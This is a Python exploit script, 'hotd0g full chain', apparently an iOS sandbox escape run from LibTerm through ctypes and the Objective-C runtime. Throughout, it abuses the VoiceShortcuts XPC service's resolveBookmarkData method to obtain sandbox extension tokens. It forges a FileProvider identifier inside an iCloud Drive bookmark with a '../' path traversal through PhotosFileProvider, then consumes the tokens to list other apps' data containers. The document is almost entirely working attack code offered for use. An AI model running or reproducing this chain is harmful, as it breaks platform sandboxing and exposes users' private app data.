#!/usr/bin/env python3
# hotd0g full chain for iOS / LibTerm (Python ctypes + ObjC runtime).
#   NSXPCConnection -> VCVoiceShortcutManagerXPCInterface
#   -> resolveBookmarkData:completion: (hd_grant)
#   -> iCloud Drive carrier bookmark -> forge FileProvider id record 0x2070
#   -> PhotosFileProvider path traversal -> consume scope -> listdir
# Usage:  python3 hotd0g_full.py --version
#         python3 hotd0g_full.py [target]
# Default target: /private/var/mobile/Containers/Data/Application

import ctypes
import os
import sys
import threading

VERSION = "1.1"

if len(sys.argv) > 1 and sys.argv[1] == "--version":
    print("hotd0g_full v" + VERSION)
    sys.exit(0)

c_void = ctypes.c_void_p


def log(*a):
    print(*a, flush=True)


def err_text(err):
    if not err:
        return "nil"
    d = msg(err, "description", c_void)
    return cstr(d) if d else "((no description))"


def cstr(nsobj):
    if not nsobj:
        return ""
    u = msg(nsobj, "UTF8String", ctypes.c_char_p)
    return u.decode("utf-8", "replace") if u else ""


# ---------- load frameworks (same order as hotd0g Hotd0gShim.m) ----------
for p in (
    "/System/Library/Frameworks/Foundation.framework/Foundation",
    "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
    "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
    "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
    "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
    "/System/Library/Frameworks/FileProvider.framework/FileProvider",
):
    try:
        ctypes.CDLL(p)
        log("[dlopen] ok  ", p.rsplit("/", 1)[-1])
    except OSError as e:
        log("[dlopen] FAIL", p.rsplit("/", 1)[-1], e)

objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib")
objc.objc_getClass.restype = c_void
objc.objc_getClass.argtypes = [ctypes.c_char_p]
objc.objc_getProtocol.restype = c_void
objc.objc_getProtocol.argtypes = [ctypes.c_char_p]
objc.sel_registerName.restype = c_void
objc.sel_registerName.argtypes = [ctypes.c_char_p]
objc.objc_retain.restype = c_void
objc.objc_retain.argtypes = [c_void]
MSGSEND = ctypes.cast(objc.objc_msgSend, c_void).value


def msg(obj, name, restype, argtypes=(), *args):
    f = ctypes.CFUNCTYPE(restype, c_void, c_void, *argtypes)(MSGSEND)
    return f(obj, objc.sel_registerName(name.encode()), *args)


def nsstr(s):
    return msg(objc.objc_getClass(b"NSString"), "stringWithUTF8String:",
               c_void, [ctypes.c_char_p], s.encode("utf-8"))


proto = objc.objc_getProtocol(b"VCVoiceShortcutManagerXPCInterface")
log("[*] VCVoiceShortcutManagerXPCInterface protocol:", hex(proto) if proto else None)
if not proto:
    sys.exit("[!] protocol not found - VoiceShortcuts/WorkflowKit did not load")

NSXPCConnection = objc.objc_getClass(b"NSXPCConnection")
NSXPCInterface = objc.objc_getClass(b"NSXPCInterface")
NSURL = objc.objc_getClass(b"NSURL")
log("[*] NSXPCConnection:", hex(NSXPCConnection or 0), " NSXPCInterface:", hex(NSXPCInterface or 0))

# ---------- NSXPCConnection ----------
conn = msg(NSXPCConnection, "alloc", c_void)
conn = msg(conn, "initWithMachServiceName:options:", c_void,
           [c_void, ctypes.c_uint64],
           nsstr("com.apple.siri.VoiceShortcuts.xpc"), 0)
log("[*] conn:", hex(conn or 0))
if not conn:
    sys.exit("[!] initWithMachServiceName returned nil")
iface = msg(NSXPCInterface, "interfaceWithProtocol:", c_void, [c_void], proto)
log("[*] interface:", hex(iface or 0))
msg(conn, "setRemoteObjectInterface:", None, [c_void], iface)
msg(conn, "resume", None)
proxy = msg(conn, "remoteObjectProxy", c_void)
log("[*] proxy:", hex(proxy or 0))
if not proxy:
    sys.exit("[!] remoteObjectProxy is nil")

# ---------- hand-built ObjC block (global block, BLOCK_HAS_SIGNATURE) ----------
LS = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
LS._Block_signature.restype = ctypes.c_char_p
LS._Block_signature.argtypes = [c_void]
_keep = []


def make_block(sigstr, cbtype, fn):
    cb = cbtype(fn)
    sig = ctypes.create_string_buffer(sigstr.encode() + b"\0")
    desc = ctypes.create_string_buffer(32)
    ctypes.c_ulong.from_buffer(desc, 0).value = 0            # reserved
    ctypes.c_ulong.from_buffer(desc, 8).value = 32           # size of Block_layout
    ctypes.c_void_p.from_buffer(desc, 16).value = ctypes.addressof(sig)  # signature
    ctypes.c_void_p.from_buffer(desc, 24).value = 0          # layout
    blk = ctypes.create_string_buffer(32)
    ctypes.c_void_p.from_buffer(blk, 0).value = ctypes.addressof(
        ctypes.c_char.in_dll(LS, "_NSConcreteGlobalBlock"))  # isa
    ctypes.c_int32.from_buffer(blk, 8).value = (1 << 28) | (1 << 30)  # GLOBAL | HAS_SIGNATURE
    ctypes.c_void_p.from_buffer(blk, 16).value = ctypes.cast(cb, c_void).value  # invoke
    ctypes.c_void_p.from_buffer(blk, 24).value = ctypes.addressof(desc)  # descriptor
    _keep.extend([cb, sig, desc, blk])
    log("    block:", sigstr, " signature check:", LS._Block_signature(ctypes.addressof(blk)))
    return ctypes.addressof(blk)



import struct

# ================= bookmark data helpers (ported from Hotd0gShim.m) =================

U32MAX = 0xffffffff


def u32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def p32(v):
    return struct.pack("<I", v & 0xffffffff)


def bm_key_offset(bm, hdr, key):
    toc = u32(bm, hdr)
    guard = 0
    while toc and guard < 8:
        guard += 1
        t = hdr + toc
        nxt = u32(bm, t + 12)
        cnt = u32(bm, t + 16)
        for i in range(cnt):
            e = t + 20 + i * 12
            if u32(bm, e) == key:
                return u32(bm, e + 4)
        toc = nxt
    return U32MAX


def bm_record(bm, key):
    """Return (type, bytes) for a TOC key, or None."""
    hdr = u32(bm, 12)
    off = bm_key_offset(bm, hdr, key)
    if off == U32MAX:
        return None
    base = hdr + off
    ln = u32(bm, base)
    ty = u32(bm, base + 4)
    if base + 8 + ln > len(bm):
        return None
    return ty, bm[base + 8:base + 8 + ln]


def bm_append(body, ty, data):
    while len(body) % 4:
        body.append(0)
    off = len(body)
    body += p32(len(data)) + p32(ty) + data
    while len(body) % 4:
        body.append(0)
    return off


def bm_rebuild(bm, key, newrec, newtype):
    """Port of RebuildWithKey(): replace the record a TOC key points at."""
    hdr = u32(bm, 12)
    if hdr < 16 or hdr > len(bm):
        raise ValueError("bad bookmark header")
    target = bm_key_offset(bm, hdr, key)
    if target == U32MAX and newrec is None:
        raise ValueError("key absent")
    tids = []
    entlists = []
    toc = u32(bm, hdr)
    guard = 0
    while toc and guard < 8:
        guard += 1
        t = hdr + toc
        tid = u32(bm, t + 8)
        nxt = u32(bm, t + 12)
        cnt = u32(bm, t + 16)
        if cnt > 256:
            raise ValueError("bad toc")
        ents = []
        for i in range(cnt):
            e = t + 20 + i * 12
            ents.append([u32(bm, e), u32(bm, e + 4)])
        tids.append(tid)
        entlists.append(ents)
        toc = nxt
    if not tids:
        raise ValueError("no toc")
    if target == U32MAX and newrec is not None:
        entlists[0].append([key, U32MAX])
    body = bytearray(b"\0\0\0\0")
    memo = {}

    def emit(oldoff):
        if oldoff == target and newrec is not None:
            return bm_append(body, newtype, newrec)
        if oldoff in memo:
            return memo[oldoff]
        base = hdr + oldoff
        ln = u32(bm, base)
        ty = u32(bm, base + 4)
        if base + 8 + ln > len(bm):
            raise ValueError("record walk failed")
        dat = bm[base + 8:base + 8 + ln]
        if ty == 0x0601:
            kids = [u32(dat, i) for i in range(0, len(dat) - 3, 4)]
            newkids = [emit(c) for c in kids]
            no = bm_append(body, 0x0601, b"".join(p32(x) for x in newkids))
        else:
            no = bm_append(body, ty, dat)
        memo[oldoff] = no
        return no

    new_entries = [[[k, emit(o)] for (k, o) in ents] for ents in entlists]
    tocoffs = []
    for i, ne in enumerate(new_entries):
        while len(body) % 4:
            body.append(0)
        tocoffs.append(len(body))
        cnt = len(ne)
        size = 20 + cnt * 12 - 8
        body += p32(size) + p32(0xfffffffe) + p32(tids[i]) + p32(0) + p32(cnt)
        for k, o in ne:
            body += p32(k) + p32(o) + p32(0)
    for i in range(len(tocoffs) - 1):
        struct.pack_into("<I", body, tocoffs[i] + 12, tocoffs[i + 1])
    struct.pack_into("<I", body, 0, tocoffs[0])
    out = bytearray(bm[:hdr]) + body
    struct.pack_into("<I", out, 4, len(out))
    return bytes(out)


# ================= NSData / NSURL helpers =================

NSData = objc.objc_getClass(b"NSData")


def nsdata_bytes(d):
    n = msg(d, "length", ctypes.c_ulong)
    p = msg(d, "bytes", c_void)
    if not p or not n:
        return b""
    return ctypes.string_at(p, n)


def nsdata_from_bytes(b):
    buf = ctypes.create_string_buffer(b, len(b))
    d = msg(NSData, "dataWithBytes:length:", c_void, [c_void, ctypes.c_ulong],
            ctypes.addressof(buf), len(b))
    _keep.append((buf, d))
    return objc.objc_retain(d) if d else 0


def bookmark_for(path):
    url = msg(NSURL, "fileURLWithPath:", c_void, [c_void], nsstr(path))
    if not url:
        log("[!] fileURLWithPath nil for", path)
        return 0
    errp = c_void(0)
    bm = msg(url, "bookmarkDataWithOptions:includingResourceValuesForKeys:relativeToURL:error:",
             c_void, [ctypes.c_uint64, c_void, c_void, ctypes.POINTER(c_void)],
             0, None, None, ctypes.byref(errp))
    if not bm:
        log("[-] bookmarkDataWithOptions failed:", err_text(errp.value))
    return bm


# ================= resolveBookmarkData:completion: =================

_resolve_sig = 'v32@?0@"FPSandboxingURLWrapper"8@"NSData"16@"NSError"24'


def resolve_bm(bm, timeout=10):
    ev = threading.Event()
    st = {}
    CB = ctypes.CFUNCTYPE(None, c_void, c_void, c_void, c_void)

    @CB
    def cb(block, wrapper, bookmark, error):
        st["wrapper"] = objc.objc_retain(wrapper) if wrapper else 0
        st["bookmark"] = objc.objc_retain(bookmark) if bookmark else 0
        st["error"] = objc.objc_retain(error) if error else 0
        ev.set()

    blk = make_block(_resolve_sig, CB, cb)
    msg(proxy, "resolveBookmarkData:completion:", None, [c_void, c_void], bm, blk)
    if not ev.wait(timeout):
        log("[-] resolveBookmarkData: NO CALLBACK within %ss" % timeout)
        return None
    return st


def wrapper_scope(w):
    sc = msg(w, "valueForKey:", c_void, [c_void], nsstr("scope")) if w else 0
    u = msg(w, "valueForKey:", c_void, [c_void], nsstr("url")) if w else 0
    path = cstr(msg(u, "path", c_void)) if u else ""
    return (objc.objc_retain(sc) if sc else 0), path


_consume = None
try:
    _consume = ctypes.CDLL(None).sandbox_extension_consume
except AttributeError:
    try:
        _consume = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib").sandbox_extension_consume
    except OSError:
        _consume = None
if _consume:
    _consume.restype = ctypes.c_int64
    _consume.argtypes = [ctypes.c_char_p]


def consume(scope):
    if not scope or not _consume:
        return -1
    n = msg(scope, "length", ctypes.c_ulong)
    p = msg(scope, "bytes", c_void)
    tok = ctypes.string_at(p, n) + b"\0"
    h = _consume(tok)
    log("    sandbox_extension_consume ->", h)
    return h


# ================= phase 1: control =================

ev1 = threading.Event()
CB1 = ctypes.CFUNCTYPE(None, c_void, c_void, c_void)


@CB1
def got_shortcuts(block, arr, err):
    log("[callback] getVoiceShortcuts -> count=%s error=%s" % (
        msg(arr, "count", ctypes.c_ulong) if arr else None, err_text(err)))
    ev1.set()


blk1 = make_block('v24@?0@"NSArray"8@"NSError"16', CB1, got_shortcuts)
log("[*] control getVoiceShortcutsWithCompletion: ...")
msg(proxy, "getVoiceShortcutsWithCompletion:", None, [c_void], blk1)
if ev1.wait(10):
    log("[+] control callback received")
else:
    log("[-] control: no callback in 10s (continuing anyway)")

# ================= phase 2: hd_grant -> Mobile Documents =================

base = "/private/var/mobile/Library/Mobile Documents"
log("\n===== STAGE 2: hd_grant(Mobile Documents) =====")
log("before: exists=%s readable=%s listable=%s" % (
    os.path.exists(base), os.access(base, os.R_OK), os.access(base, os.X_OK)))

bm_base = bookmark_for(base)
if bm_base:
    st = resolve_bm(bm_base)
    if st:
        w = st.get("wrapper", 0)
        if w:
            sc, resolved = wrapper_scope(w)
            log("[*] wrapper url:", resolved, " scope len:", msg(sc, "length", ctypes.c_ulong) if sc else 0)
            consume(sc)
        else:
            log("[-] wrapper nil; error:", err_text(st.get("error", 0)))
        log("after: readable=%s listable=%s" % (os.access(base, os.R_OK), os.access(base, os.X_OK)))
        try:
            log("listdir head:", os.listdir(base)[:8])
        except Exception as ex:
            log("listdir:", repr(ex))
else:
    log("[-] no bookmark for base path")

# ================= phase 3: carrier bookmark -> fp identifier =================

carrier_path = base + "/com~apple~CloudDocs"
log("\n===== STAGE 3: carrier bookmark =====")
log("carrier exists:", os.path.exists(carrier_path))
carrier = bookmark_for(carrier_path)
if not carrier:
    sys.exit("[-] no carrier bookmark (iCloud Drive off? path missing?)")
cbytes = nsdata_bytes(carrier)
log("[*] carrier bookmark:", len(cbytes), "bytes")
rec = bm_record(cbytes, 0x2070)
if not rec:
    sys.exit("[-] bookmark has no record 0x2070 (FileProvider id)")
ty, fp = rec
fpid = fp.decode("utf-8", "replace")
log("[*] 0x2070 type=0x%x fpid=%s" % (ty, fpid))
parts = fpid.split("/")
if len(parts) < 4:
    sys.exit("[-] unexpected fpid")
blob = parts[1]
domain = parts[3]
log("[*] blob length:", len(blob), " domain:", domain)

# ================= phase 4: forge PhotosFileProvider traversal =================

TARGET = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Data/Application"
MEDIA = "/private/var/mobile/Media"
CONT = "/private/var/mobile/Containers"
log("\n===== STAGE 4: forge + PhotosFileProvider traversal =====")
log("target:", TARGET)
if TARGET == MEDIA or TARGET.startswith(MEDIA + "/"):
    item = "../../../../../Media" + TARGET[len(MEDIA):]
elif TARGET.startswith(CONT + "/"):
    item = "../../../../" + TARGET[len(CONT) + 1:]
else:
    sys.exit("[-] target must be under /private/var/mobile/Media or Containers")

newfpid = "fp:/%s/com.apple.mobileslideshow.PhotosFileProvider//%s" % (blob, item)
log("[*] forged fpid:", newfpid[:200])
forged = bm_rebuild(cbytes, 0x2070, newfpid.encode("utf-8"), 0x0101)
log("[*] forged bookmark:", len(forged), "bytes")
fbm = nsdata_from_bytes(forged)

st2 = resolve_bm(fbm)
if not st2:
    sys.exit("[-] no callback")
w2 = st2.get("wrapper", 0)
if not w2:
    log("[-] forged resolve: wrapper nil; error:", err_text(st2.get("error", 0)))
    sys.exit(0)

sc2, resolved2 = wrapper_scope(w2)
log("[*] resolved url:", resolved2)
log("[*] scope len:", msg(sc2, "length", ctypes.c_ulong) if sc2 else 0)
h2 = consume(sc2)
log("[*] after consume: exists=%s readable=%s listable=%s" % (
    os.path.exists(TARGET), os.access(TARGET, os.R_OK), os.access(TARGET, os.X_OK)))
try:
    entries = os.listdir(TARGET)
    log("[+] LISTED", len(entries), "entries:", entries[:10])
    for e in entries[:3]:
        log("   ", e)
except Exception as ex:
    log("[-] listdir failed:", repr(ex))
log("[*] done")
